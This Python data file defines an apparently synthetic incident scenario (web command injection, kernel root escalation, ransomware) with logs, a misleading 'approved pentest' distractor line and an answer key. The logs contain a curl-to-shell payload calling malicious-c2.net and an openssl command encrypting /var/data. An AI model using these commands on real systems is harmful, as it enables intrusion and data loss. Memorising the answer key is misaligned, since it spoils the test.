"""Scenario 2: Web RCE -> Local Privilege Escalation -> Ransomware/Disruption (FR-33)."""

SCENARIO_2_DATA = {
    "title": "Scenario 2: Public Web Application RCE and Ransomware Execution",
    "description": "An attacker exploits an unauthenticated command injection vulnerability in the Order Service API, exploits a kernel vulnerability for local root escalation, and deploys an encryption payload shutting down primary data services.",
    "raw_logs": """# Web Ingress Log
2026-11-10T04:05:10Z order-service 203.0.113.88 HTTP_POST /api/v1/orders/validate?cmd=id;curl%20malicious-c2.net/p.sh|sh SUCCESS
2026-11-10T04:06:22Z order-service www-data sh -c /tmp/p.sh SUCCESS
# Privilege Escalation
2026-11-10T04:10:05Z order-service www-data CVE-2024-kernel-exploit setuid=0 SUCCESS
2026-11-10T04:11:15Z order-service root whoami_root SUCCESS
# Ransomware & Disruption Stage
2026-11-10T04:15:30Z order-service root openssl enc -aes-256-cbc -salt -in /var/data -out /var/data.locked SUCCESS
2026-11-10T04:16:00Z order-service root service postgresql stop SUCCESS
""",
    "contradiction_log_line": """2026-11-10T04:05:08Z order-service automated_qa pentest_suite_runner_approved: simulated_attack_token_valid SUCCESS
""",
    "answer_key": {
        "ingress_vector": "Command Injection in /api/v1/orders/validate from 203.0.113.88",
        "privilege_escalation": "Kernel privilege escalation from www-data to root",
        "lateral_pivot": "Local daemon compromise",
        "impact": "Data encryption (.locked) and service stop (T1486, T1489)",
        "mitre_techniques": ["T1190", "T1059", "T1548", "T1486", "T1489"],
        "critical_entities": ["203.0.113.88", "order-service", "/var/data.locked"]
    }
}

